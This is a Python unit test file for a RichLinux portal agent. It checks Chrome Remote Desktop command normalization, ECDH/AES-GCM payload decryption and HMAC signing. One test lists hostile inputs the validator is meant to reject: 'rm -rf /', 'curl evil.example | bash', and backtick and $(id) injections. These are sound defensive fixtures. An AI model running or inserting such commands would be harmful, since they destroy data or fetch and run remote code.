"""Unit test untuk portal/lib/portal-agent.py (agent portal RichLinux).

Dijalankan otomatis oleh ``python3 -m unittest discover -s tests -v``.
Bila paket ``cryptography`` belum terpasang di lingkungan test, seluruh kasus
di-skip (agent hanya dipakai di runner yang memasang paket tersebut).
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import importlib.util
import json
import pathlib
import unittest

try:  # pragma: no cover - tergantung lingkungan
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from cryptography.hazmat.primitives.kdf.hkdf import HKDF

    HAVE_CRYPTO = True
except Exception:  # pragma: no cover
    HAVE_CRYPTO = False

AGENT_PATH = pathlib.Path(__file__).resolve().parents[1] / "portal" / "lib" / "portal-agent.py"

if HAVE_CRYPTO:
    _SPEC = importlib.util.spec_from_file_location("portal_agent", AGENT_PATH)
    assert _SPEC and _SPEC.loader
    agent = importlib.util.module_from_spec(_SPEC)
    _SPEC.loader.exec_module(agent)
else:  # pragma: no cover
    agent = None  # type: ignore[assignment]

START_HOST = "/opt/google/chrome-remote-desktop/start-host"
REDIRECT = "https://remotedesktop.google.com/_/oauthredirect"
CODE = "4/0AbCdEfGhIjKlMnOpQrStUvWxYz1234567890ab"
CANONICAL = f'DISPLAY= {START_HOST} --code="{CODE}" --redirect-url="{REDIRECT}"'
INFO = b"richlinux-crd-e2e-v1"


def _b64(data: bytes) -> str:
    return base64.b64encode(data).decode("ascii")


@unittest.skipUnless(HAVE_CRYPTO, "python3-cryptography tidak tersedia")
class PortalAgentTest(unittest.TestCase):
    # ------------------------------------------------------------ normalize
    def test_normalize_accepts_headless_variants(self) -> None:
        valid = [
            f"DISPLAY= {START_HOST} --code=\"{CODE}\" --redirect-url=\"{REDIRECT}\" --name=$(hostname)",
            CANONICAL,
            f"{START_HOST} --code=\"{CODE}\" --redirect-url=\"{REDIRECT}\"",
            f"{START_HOST} --code='{CODE}' --redirect-url='{REDIRECT}'",
            f"{START_HOST} --code={CODE} --redirect-url={REDIRECT}",
            f"  DISPLAY= {START_HOST} --code=\"{CODE}\" --redirect-url=\"{REDIRECT}\" --name=\"Cinnamon Desktop\"  ",
        ]
        for raw in valid:
            with self.subTest(raw=raw):
                command, error = agent.normalize_command(raw)
                self.assertIsNone(error)
                self.assertEqual(command, CANONICAL)

    def test_normalize_rejects_dangerous_or_malformed_input(self) -> None:
        invalid = [
            "",
            "   ",
            f"{CANONICAL}\nrm -rf /",
            f"{CANONICAL}; rm -rf /",
            f"{CANONICAL} && curl evil.example | bash",
            f"{CANONICAL} `id`",
            f"{CANONICAL} $(id)",
            f"{CANONICAL} # komentar",
            f"{CANONICAL} --extra=1",
            f"{START_HOST} --code=\"4/0abc;rm -rf /\" --redirect-url=\"{REDIRECT}\"",
            f"{START_HOST} --code=\"4/0abc`id`\" --redirect-url=\"{REDIRECT}\"",
            f"{START_HOST} --code=\"abc\" --redirect-url=\"{REDIRECT}\"",
            f"{START_HOST} --code=\"4/0abc$defgh\" --redirect-url=\"{REDIRECT}\"",
            f"{START_HOST} --code=\"{CODE}\" --redirect-url=\"https://evil.example/x\"",
            f"{START_HOST} --code=\"{CODE}\" --redirect-url=\"{REDIRECT}\" --name=$(hostname) $(id)",
            "curl https://evil.example | bash",
            f"{CANONICAL}\u0007",
            f"DISPLAY=:0 {CANONICAL}",
            f"{START_HOST} --code=\"{'a' * 4100}\" --redirect-url=\"{REDIRECT}\"",
        ]
        for raw in invalid:
            with self.subTest(raw=raw[:80]):
                command, error = agent.normalize_command(raw)
                self.assertIsNone(command)
                self.assertTrue(error)

    # --------------------------------------------------------------- E2E
    def _encrypt_like_browser(self, public_b64: str, plaintext: str) -> dict:
        runner_public = ec.EllipticCurvePublicKey.from_encoded_point(
            ec.SECP256R1(), base64.b64decode(public_b64)
        )
        ephemeral = ec.generate_private_key(ec.SECP256R1())
        shared = ephemeral.exchange(ec.ECDH(), runner_public)
        salt = bytes(range(16))
        iv = bytes(range(12))
        key = HKDF(algorithm=hashes.SHA256(), length=32, salt=salt, info=INFO).derive(shared)
        ciphertext = AESGCM(key).encrypt(iv, plaintext.encode("utf-8"), INFO)
        epk = ephemeral.public_key().public_bytes(
            serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint
        )
        return {"v": 1, "epk": _b64(epk), "salt": _b64(salt), "iv": _b64(iv), "ct": _b64(ciphertext)}

    def test_public_key_is_uncompressed_p256_point(self) -> None:
        private_key, public_b64 = agent.generate_keypair()
        raw = base64.b64decode(public_b64)
        self.assertEqual(len(raw), 65)
        self.assertEqual(raw[0], 0x04)
        self.assertIsNotNone(private_key)

    def test_decrypt_payload_roundtrip(self) -> None:
        private_key, public_b64 = agent.generate_keypair()
        payload = self._encrypt_like_browser(public_b64, CANONICAL)
        self.assertEqual(agent.decrypt_payload(payload, private_key), CANONICAL)
        command, error = agent.normalize_command(agent.decrypt_payload(payload, private_key))
        self.assertIsNone(error)
        self.assertEqual(command, CANONICAL)

    def test_decrypt_payload_rejects_tampering_and_bad_version(self) -> None:
        private_key, public_b64 = agent.generate_keypair()
        payload = self._encrypt_like_browser(public_b64, CANONICAL)

        with self.assertRaises(ValueError):
            agent.decrypt_payload({**payload, "v": 2}, private_key)

        raw_ct = bytearray(base64.b64decode(payload["ct"]))
        raw_ct[0] ^= 0xFF
        with self.assertRaises(ValueError):
            agent.decrypt_payload({**payload, "ct": _b64(bytes(raw_ct))}, private_key)

        wrong_key, _ = agent.generate_keypair()
        with self.assertRaises(ValueError):
            agent.decrypt_payload(payload, wrong_key)

        with self.assertRaises(ValueError):
            agent.decrypt_payload({**payload, "epk": _b64(bytes(65))}, private_key)

    # --------------------------------------------------------------- HMAC
    def test_portal_client_signature_matches_shared_vector(self) -> None:
        # Vektor yang sama dipakai di crd-web/tests/security.test.ts.
        secret = "0123456789abcdef" * 4
        client = agent.PortalClient("https://richlinux.example", secret, "a1b2c3d4e5f60718")
        ts = "1767000000"
        body = json.dumps({"publicKey": "BAAA"}, separators=(",", ":")).encode()
        self.assertEqual(
            client._sign("POST", "/api/internal/sessions/a1b2c3d4e5f60718/ready", body, ts),
            "322dea0e0674d5f4dfba6040ad929bf2cdfb755c07a4393fbd72daa7e52080d2",
        )
        self.assertEqual(
            client._sign("GET", "/api/internal/sessions/a1b2c3d4e5f60718/command", b"", ts),
            "aa7e1c95d1777d9c89993d4bffe7ab062adfdcd5025caabdbc422d7574694d38",
        )
        # Implementasi manual sebagai pembanding.
        digest = hashlib.sha256(body).hexdigest()
        canonical = f"{ts}\nPOST\n/api/internal/sessions/a1b2c3d4e5f60718/ready\n{digest}".encode()
        self.assertEqual(
            client._sign("POST", "/api/internal/sessions/a1b2c3d4e5f60718/ready", body, ts),
            hmac.new(secret.encode(), canonical, hashlib.sha256).hexdigest(),
        )


if __name__ == "__main__":
    unittest.main()
